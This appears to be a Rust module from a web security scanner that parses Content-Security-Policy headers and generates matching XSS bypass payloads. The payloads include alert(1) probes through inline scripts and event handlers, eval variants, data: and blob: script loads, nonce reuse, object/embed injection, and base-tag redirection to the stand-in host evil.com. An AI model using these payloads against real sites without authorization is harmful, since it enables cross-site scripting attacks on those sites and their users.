//! CSP bypass payloads generated based on Content-Security-Policy analysis.
//!
//! These payloads exploit specific weaknesses in CSP configurations:
//! - `unsafe-inline`: Direct inline script execution
//! - `unsafe-eval`: eval()-based execution
//! - Missing `base-uri`: `<base>` tag injection to redirect relative URLs
//! - Missing `object-src`: Plugin-based execution
//! - An allowed host that serves a script gadget ([`crate::payload::gadget_db`])
//! - `data:` scheme allowed in script-src
//! - `strict-dynamic` with a nonce: nonce reuse
//! - `require-trusted-types-for` / `trusted-types`: parsed for awareness so a
//!   nonce/hash-only CSP is classified hardened-vs-gadget-bypassable

use crate::payload::gadget_db::{ScriptGadget, gadgets_allowed_by};
use crate::scanning::markers;

/// Parsed CSP directives relevant to XSS bypass.
#[derive(Debug, Clone, Default)]
pub struct CspAnalysis {
    /// True when the policy came from `Content-Security-Policy-Report-Only`,
    /// which enforces nothing — it only emits violation reports. Set by the
    /// caller that read the header (`analyze_csp` cannot know which header the
    /// value came from) and defaults to `false` (enforcing).
    ///
    /// Every directive field below is populated verbatim regardless, so a
    /// consumer that treats the policy as a restriction — rather than as a hint
    /// about what the site intends — must check this first.
    pub report_only: bool,
    pub has_unsafe_inline: bool,
    pub has_unsafe_eval: bool,
    pub has_strict_dynamic: bool,
    pub allows_data_scheme: bool,
    pub allows_blob_scheme: bool,
    pub missing_base_uri: bool,
    pub missing_object_src: bool,
    pub missing_script_src: bool,
    /// `connect-src`, or `default-src` in its place, does not allow every URL
    /// (`data:` and any host).
    pub restricts_connections: bool,
    pub whitelisted_domains: Vec<String>,
    /// Base64 values of every `'nonce-…'` source expression in `script-src`
    /// (the token between `'nonce-` and the closing quote, case preserved).
    /// A reflected or otherwise predictable nonce lets an injected
    /// `<script nonce=…>` execute even under `strict-dynamic`.
    pub nonce_values: Vec<String>,
    /// Full `sha256-…` / `sha384-…` / `sha512-…` tokens (without the quotes)
    /// from `script-src`. Presence marks a hash-pinned CSP.
    pub hash_values: Vec<String>,
    /// `true` when `require-trusted-types-for 'script'` is enforced, so the
    /// browser routes every DOM-XSS sink string through a Trusted Types policy.
    /// Threaded into the AST DOM analyzer to gate default-policy suppression.
    pub require_trusted_types_for: bool,
    /// The `trusted-types` directive's allow-list values when present
    /// (policy names, plus keywords like `'none'` / `'allow-duplicates'` with
    /// quotes stripped). `Some(empty)` means `trusted-types;` with no value,
    /// which forbids creating any policy. `None` means the directive is absent.
    pub trusted_types: Option<Vec<String>>,
}

impl CspAnalysis {
    /// `true` when `script-src` is pinned to nonces and/or hashes — the modern
    /// allowlist-free shape. On its own this is the *hardened* form; it only
    /// becomes gadget-bypassable when paired with `strict-dynamic`, a reflected
    /// nonce, or a whitelisted host (see [`is_gadget_bypassable`]).
    ///
    /// [`is_gadget_bypassable`]: CspAnalysis::is_gadget_bypassable
    pub(crate) fn is_nonce_or_hash_based(&self) -> bool {
        !self.nonce_values.is_empty() || !self.hash_values.is_empty()
    }

    /// Whether an injected handler or inline `<script>` runs: a nonce, a hash or
    /// `'strict-dynamic'` turns `'unsafe-inline'` off.
    pub(crate) fn runs_inline(&self) -> bool {
        self.missing_script_src
            || self.report_only
            || (self.has_unsafe_inline
                && !self.has_strict_dynamic
                && !self.is_nonce_or_hash_based())
    }

    /// The gadgets the policy lets an injected `<script src>` load.
    fn gadgets(&self) -> impl Iterator<Item = &'static ScriptGadget> {
        self.whitelisted_domains
            .iter()
            .filter(|_| !self.has_strict_dynamic)
            .flat_map(|source| gadgets_allowed_by(source))
    }

    /// `true` when the script policy is realistically defeatable: it runs inline
    /// script, allows a host that serves a known gadget, or pins a nonce under
    /// `strict-dynamic` that may be predictable.
    ///
    /// A bare nonce/hash is deliberately *not* treated as bypassable here: a
    /// per-response random nonce is the hardened shape, and nonce reuse only
    /// works when the nonce is predictable or reflected — a contingency we
    /// can't read off the header. (Under `strict-dynamic` we still emit a
    /// best-effort reuse payload, but that path is gated on `has_strict_dynamic`.)
    pub(crate) fn is_gadget_bypassable(&self) -> bool {
        self.runs_inline() || self.has_strict_dynamic || self.gadgets().next().is_some()
    }

    /// `true` when `script-src` is a genuinely hardened nonce/hash policy with
    /// no escape hatch we know how to bypass: nonce/hash based, no
    /// `strict-dynamic`, no `unsafe-*`, and no whitelisted gadget host. Useful
    /// for reporting/telemetry; the payload generator simply emits nothing
    /// actionable in this case.
    pub(crate) fn is_hardened(&self) -> bool {
        self.is_nonce_or_hash_based() && !self.is_gadget_bypassable()
    }
}

/// Most distinct policies of a comma-separated list that are analysed.
const MAX_CSP_POLICIES: usize = 64;

/// Analyze a policy read from the response header (or `<meta http-equiv>`)
/// named `header_name`. A `Content-Security-Policy-Report-Only` policy enforces
/// nothing, so it is marked [`CspAnalysis::report_only`] and its
/// `require-trusted-types-for` is dropped — letting it drive Trusted Types
/// suppression in the AST analyzer would be a false negative. The bypass-payload
/// fields stay as parsed. Every surface that reads a policy goes through this.
///
/// `csp_value` may be a comma-separated policy *list* (repeated header lines,
/// or a header plus `<meta>` policies — see `select_csp_policy`). Each policy
/// is analysed on its own and the results are combined with
/// [`merge_policies`]: the browser enforces every policy, so something is only
/// permitted when all of them permit it.
pub(crate) fn analyze_csp_from(header_name: &str, csp_value: &str) -> CspAnalysis {
    // Distinct policies only, capped: a hostile page can carry hundreds of
    // thousands of `<meta>` policies. Dropping the tail can only loosen the
    // intersection, i.e. emit extra bypass payloads, never lose a finding.
    let mut seen = std::collections::HashSet::new();
    let mut analysis = csp_value
        .split(',')
        .map(str::trim)
        .filter(|p| !p.is_empty() && seen.insert(*p))
        .take(MAX_CSP_POLICIES)
        .map(analyze_csp)
        .reduce(merge_policies)
        .unwrap_or_else(|| analyze_csp(csp_value));
    // `merge_policies` appends; dedup the unioned hosts once, keeping order.
    let mut hosts = std::collections::HashSet::new();
    analysis
        .whitelisted_domains
        .retain(|d| hosts.insert(d.clone()));
    if !header_name.eq_ignore_ascii_case("content-security-policy") {
        analysis.report_only = true;
        analysis.require_trusted_types_for = false;
    }
    analysis
}

/// Combine the analyses of two policies enforced together. A script-execution
/// permission survives only when *both* policies grant it (a policy with no
/// `script-src` / `default-src` grants everything), while a restriction from
/// either one applies. Fields that only seed bypass payloads (nonces, hashes,
/// whitelisted hosts, `strict-dynamic`) are unioned: an extra candidate
/// payload costs a request, a dropped one costs a finding.
fn merge_policies(mut a: CspAnalysis, b: CspAnalysis) -> CspAnalysis {
    let both = |x: &CspAnalysis, y: &CspAnalysis, f: fn(&CspAnalysis) -> bool| {
        (x.missing_script_src || f(x)) && (y.missing_script_src || f(y))
    };
    let missing_script_src = a.missing_script_src && b.missing_script_src;
    let permits = |f: fn(&CspAnalysis) -> bool| !missing_script_src && both(&a, &b, f);
    let (has_unsafe_inline, has_unsafe_eval) = (
        permits(|p| p.has_unsafe_inline),
        permits(|p| p.has_unsafe_eval),
    );
    let (allows_data_scheme, allows_blob_scheme) = (
        permits(|p| p.allows_data_scheme),
        permits(|p| p.allows_blob_scheme),
    );
    // Appended in place (O(b), not O(a + b)); duplicate hosts are removed by
    // the caller.
    a.whitelisted_domains
        .extend(b.whitelisted_domains.iter().cloned());
    a.nonce_values.extend(b.nonce_values.iter().cloned());
    a.hash_values.extend(b.hash_values.iter().cloned());
    CspAnalysis {
        report_only: a.report_only && b.report_only,
        has_unsafe_inline,
        has_unsafe_eval,
        allows_data_scheme,
        allows_blob_scheme,
        has_strict_dynamic: a.has_strict_dynamic || b.has_strict_dynamic,
        missing_base_uri: a.missing_base_uri && b.missing_base_uri,
        missing_object_src: a.missing_object_src && b.missing_object_src,
        missing_script_src,
        restricts_connections: a.restricts_connections || b.restricts_connections,
        whitelisted_domains: a.whitelisted_domains,
        nonce_values: a.nonce_values,
        hash_values: a.hash_values,
        require_trusted_types_for: a.require_trusted_types_for || b.require_trusted_types_for,
        trusted_types: match (a.trusted_types, b.trusted_types) {
            // A policy name must be allowed by every `trusted-types` directive.
            // Hashed: a `<meta>` policy can list ~1M names, and a linear
            // `contains` per name made the intersection quadratic.
            (Some(x), Some(y)) => {
                let allowed: std::collections::HashSet<&String> = y.iter().collect();
                Some(x.into_iter().filter(|n| allowed.contains(n)).collect())
            }
            (x, y) => x.or(y),
        },
    }
}

/// Parse a CSP header value into an analysis struct.
pub(crate) fn analyze_csp(csp_value: &str) -> CspAnalysis {
    let mut analysis = CspAnalysis::default();

    let directives = csp_value.split(';').map(str::trim);

    let mut has_script_src = false;
    let mut has_default_src = false;
    let mut has_base_uri = false;
    let mut has_object_src = false;
    // `default-src` governs scripts ONLY when `script-src`/`script-src-elem` is
    // absent — CSP spec: a present `script-src` fully overrides `default-src`
    // for script resources. Stash default-src's script-relevant flags and fold
    // them in after the loop, so `script-src 'nonce-x'; default-src
    // 'unsafe-inline'` is not misread as inline-allowed (which flipped a
    // nonce-hardened policy to "gadget-bypassable").
    let mut default_src_values: Vec<&str> = Vec::new();
    let mut connect_src_values: Option<Vec<&str>> = None;

    for directive in directives {
        let parts: Vec<&str> = directive.split_whitespace().collect();
        if parts.is_empty() {
            continue;
        }
        let name = crate::utils::search::ascii_lowercase(parts[0]);
        let values: Vec<&str> = parts[1..].to_vec();

        match name.as_ref() {
            "script-src" | "script-src-elem" => {
                has_script_src = true;
                for v in &values {
                    apply_script_source(&mut analysis, v);
                }
            }
            "default-src" => {
                has_default_src = true;
                default_src_values.extend(values.iter().copied());
            }
            "connect-src" => {
                connect_src_values.get_or_insert(values);
            }
            "base-uri" => {
                has_base_uri = true;
            }
            "object-src" => {
                has_object_src = true;
            }
            "require-trusted-types-for" => {
                // The only defined value is `'script'`; its presence enforces
                // Trusted Types on DOM-XSS sinks.
                for v in &values {
                    if v.trim_matches('\'').eq_ignore_ascii_case("script") {
                        analysis.require_trusted_types_for = true;
                    }
                }
            }
            "trusted-types" => {
                // Record the allow-list (policy names / keywords, quotes
                // stripped). `trusted-types;` with no value → `Some(empty)`.
                let collected: Vec<String> = values
                    .iter()
                    .map(|s| s.trim_matches('\'').to_string())
                    .filter(|s| !s.is_empty())
                    .collect();
                analysis.trusted_types = Some(collected);
            }
            _ => {}
        }
    }

    // Fold in default-src's script sources only when no script-src overrode
    // it, through the same token handling as `script-src`, so `data:`,
    // `blob:`, hosts, nonces, hashes and `'strict-dynamic'` all carry over.
    if !has_script_src {
        for v in &default_src_values {
            apply_script_source(&mut analysis, v);
        }
    }

    analysis.missing_script_src = !has_script_src && !has_default_src;
    let connect_values = connect_src_values
        .as_ref()
        .or(has_default_src.then_some(&default_src_values));
    // Any one of these lets the page load something the attacker wrote.
    analysis.restricts_connections = connect_values.is_some_and(|values| {
        !values.iter().any(|v| {
            matches!(
                v.to_ascii_lowercase().as_str(),
                "*" | "data:" | "https:" | "http:"
            )
        })
    });
    analysis.missing_base_uri = !has_base_uri;
    // `object-src` falls back to `default-src`, so an object/embed `data:`
    // payload only stays viable when that fallback itself permits `data:`.
    analysis.missing_object_src = !has_object_src
        && (!has_default_src
            || default_src_values
                .iter()
                .any(|v| v.eq_ignore_ascii_case("data:")));

    analysis
}

/// Record one `script-src` (or script-governing `default-src`) source
/// expression on `analysis`.
fn apply_script_source(analysis: &mut CspAnalysis, v: &str) {
    let lower = crate::utils::search::ascii_lowercase(v);
    if lower == "'unsafe-inline'" {
        analysis.has_unsafe_inline = true;
    }
    if lower == "'unsafe-eval'" {
        analysis.has_unsafe_eval = true;
    }
    if lower == "'strict-dynamic'" {
        analysis.has_strict_dynamic = true;
    }
    if lower == "data:" {
        analysis.allows_data_scheme = true;
    }
    if lower == "blob:" {
        analysis.allows_blob_scheme = true;
    }
    // `'nonce-<base64>'`: capture the base64 (case-sensitive, so read from the
    // original token, not the lowercased one).
    if let Some(nonce) = parse_nonce_token(v, &lower) {
        analysis.nonce_values.push(nonce);
    }
    // `'sha256-…'` / `'sha384-…'` / `'sha512-…'`.
    if let Some(hash) = parse_hash_token(v, &lower) {
        analysis.hash_values.push(hash);
    }
    // Collect whitelisted domains (not keywords). Nonce/hash tokens start with
    // `'` so they're excluded here too.
    if !lower.starts_with('\'') && lower != "data:" && lower != "blob:" {
        analysis.whitelisted_domains.push(v.to_string());
    }
}

/// Extract the base64 payload of a `'nonce-<base64>'` source expression. The
/// nonce is case-sensitive, so it is sliced from the original `token` while the
/// already-lowercased `lower` drives the (case-insensitive) prefix/suffix match.
fn parse_nonce_token(token: &str, lower: &str) -> Option<String> {
    const PREFIX: &str = "'nonce-";
    if lower.starts_with(PREFIX) && lower.ends_with('\'') && token.len() > PREFIX.len() {
        let inner = &token[PREFIX.len()..token.len() - 1];
        if !inner.is_empty() {
            return Some(inner.to_string());
        }
    }
    None
}

/// Extract a `sha256-…` / `sha384-…` / `sha512-…` token (algorithm prefix kept,
/// surrounding quotes dropped) from a hash source expression.
fn parse_hash_token(token: &str, lower: &str) -> Option<String> {
    let is_hash = lower.starts_with("'sha256-")
        || lower.starts_with("'sha384-")
        || lower.starts_with("'sha512-");
    if is_hash && lower.ends_with('\'') && token.len() > 2 {
        return Some(token[1..token.len() - 1].to_string());
    }
    None
}

/// Most distinct `'nonce-…'` values that seed nonce-reuse payloads. Real
/// policies carry one or two.
const MAX_NONCE_PAYLOADS: usize = 4;

/// Most script gadgets sent to one parameter. They differ only in the host that
/// serves the script, and every one was seen to run.
const MAX_GADGET_PAYLOADS: usize = 3;

/// Whether `payload` runs under a policy that blocks inline script, by loading a
/// script that the policy allows.
pub(crate) fn loads_allowed_script(payload: &str) -> bool {
    payload.starts_with("<script src=")
}

/// Generate CSP bypass payloads based on CSP analysis.
pub(crate) fn get_csp_bypass_payloads(analysis: &CspAnalysis) -> Vec<String> {
    let class_marker = markers::class_marker();
    let id_marker = markers::id_marker();
    let mut payloads = Vec::new();

    // No script-src or default-src → CSP doesn't restrict scripts at all
    if analysis.missing_script_src {
        payloads.push(format!("<script class={}>alert(1)</script>", class_marker));
        payloads.push(format!(
            "<img src=x onerror=alert(1) class={}>",
            class_marker
        ));
        return payloads;
    }

    // unsafe-inline: direct inline script/event handler execution
    if analysis.runs_inline() {
        // A report-only policy blocks nothing: the catalog runs as it is.
        if analysis.report_only {
            return payloads;
        }
        payloads.push(format!("<script class={}>alert(1)</script>", class_marker));
        payloads.push(format!(
            "<img src=x onerror=alert(1) class={}>",
            class_marker
        ));
        payloads.push(format!("<svg onload=alert(1) class={}>", class_marker));
        payloads.push(format!(
            "<div onmouseover=alert(1) class={}>hover</div>",
            class_marker
        ));
        // These need inline script themselves, so neither source helps alone.
        if analysis.has_unsafe_eval {
            payloads.push(format!(
                "<img src=x onerror=eval('alert(1)') class={}>",
                class_marker
            ));
            payloads.push(format!(
                "<img src=x onerror=setTimeout('alert(1)') class={}>",
                class_marker
            ));
            payloads.push(format!(
                "<img src=x onerror=Function('alert(1)')() class={}>",
                class_marker
            ));
            payloads.push(format!(
                "<img src=x onerror=new(Function)('alert(1)')() id={}>",
                id_marker
            ));
        }
        if analysis.allows_blob_scheme {
            payloads.push(format!(
                "<script class={}>{{var b=new Blob(['alert(1)'],{{type:'text/javascript'}});var u=URL.createObjectURL(b);var s=document.createElement('script');s.src=u;document.head.appendChild(s)}}</script>",
                class_marker
            ));
        }
    } else {
        // Strict-dynamic turns scheme and host sources off alike.
        if analysis.allows_data_scheme && !analysis.has_strict_dynamic {
            payloads.push(format!(
                "<script src=data:text/javascript,alert(1) class={}></script>",
                class_marker
            ));
        }
        // Collected before formatting: a hostile `<meta>` policy can list
        // ~1M hosts that all allow the same gadget.
        let mut picked: Vec<&ScriptGadget> = Vec::new();
        for gadget in analysis.gadgets() {
            if !picked.iter().any(|g| std::ptr::eq(*g, gadget)) {
                picked.push(gadget);
                if picked.len() == MAX_GADGET_PAYLOADS {
                    break;
                }
            }
        }
        payloads.extend(picked.into_iter().map(ScriptGadget::payload));
    }

    if analysis.allows_data_scheme {
        payloads.push(format!(
            "<iframe src=\"data:text/html,<script>alert(1)</script>\" class={}></iframe>",
            class_marker
        ));
    }

    // Missing base-uri → base tag injection to hijack relative script loads
    if analysis.missing_base_uri {
        payloads.push(format!(
            "<base href=\"https://evil.com/\" class={}>",
            class_marker
        ));
        payloads.push(format!("<base href=\"//evil.com/\" id={}>", id_marker));
    }

    // Missing object-src → object/embed injection
    if analysis.missing_object_src {
        payloads.push(format!(
            "<object data=\"data:text/html,<script>alert(1)</script>\" class={}></object>",
            class_marker
        ));
        payloads.push(format!(
            "<embed src=\"data:text/html,<script>alert(1)</script>\" class={}>",
            class_marker
        ));
    }

    // `strict-dynamic` ignores hosts, so only a script with the right nonce loads.
    if analysis.has_strict_dynamic {
        // Nonce reuse: an injected <script> bearing a captured nonce executes
        // when that nonce is static / predictable / reflected into the sink.
        // The nonce value is quoted: base64 nonces routinely contain `=` (and
        // sometimes `+`/`/`), which are invalid in an unquoted HTML attribute
        // value and would truncate the nonce so it no longer matches the CSP.
        // Capped: the policy is attacker-controlled response data, and each
        // nonce costs two payloads on every parameter (dedup cannot collapse
        // them, the nonce is embedded).
        let mut nonces: Vec<&String> = Vec::new();
        for n in &analysis.nonce_values {
            if nonces.len() == MAX_NONCE_PAYLOADS {
                break;
            }
            if !nonces.contains(&n) {
                nonces.push(n);
            }
        }
        for nonce in nonces {
            payloads.push(format!(
                "<script nonce=\"{}\" class={}>alert(1)</script>",
                nonce, class_marker
            ));
            payloads.push(format!(
                "<script nonce=\"{}\" src=\"data:text/javascript,alert(1)\" id={}></script>",
                nonce, id_marker
            ));
        }
    }

    dedup_preserve_order(payloads)
}

/// De-duplicate payloads while preserving first-occurrence order. The gadget DB
/// can yield the same template for several matching host patterns (e.g. a
/// `jquery`/`ajax.googleapis.com` double match), so collapse repeats to keep the
/// per-parameter request count from growing.
fn dedup_preserve_order(payloads: Vec<String>) -> Vec<String> {
    let mut seen = std::collections::HashSet::with_capacity(payloads.len());
    payloads
        .into_iter()
        .filter(|p| seen.insert(p.clone()))
        .collect()
}

#[cfg(test)]
mod tests;
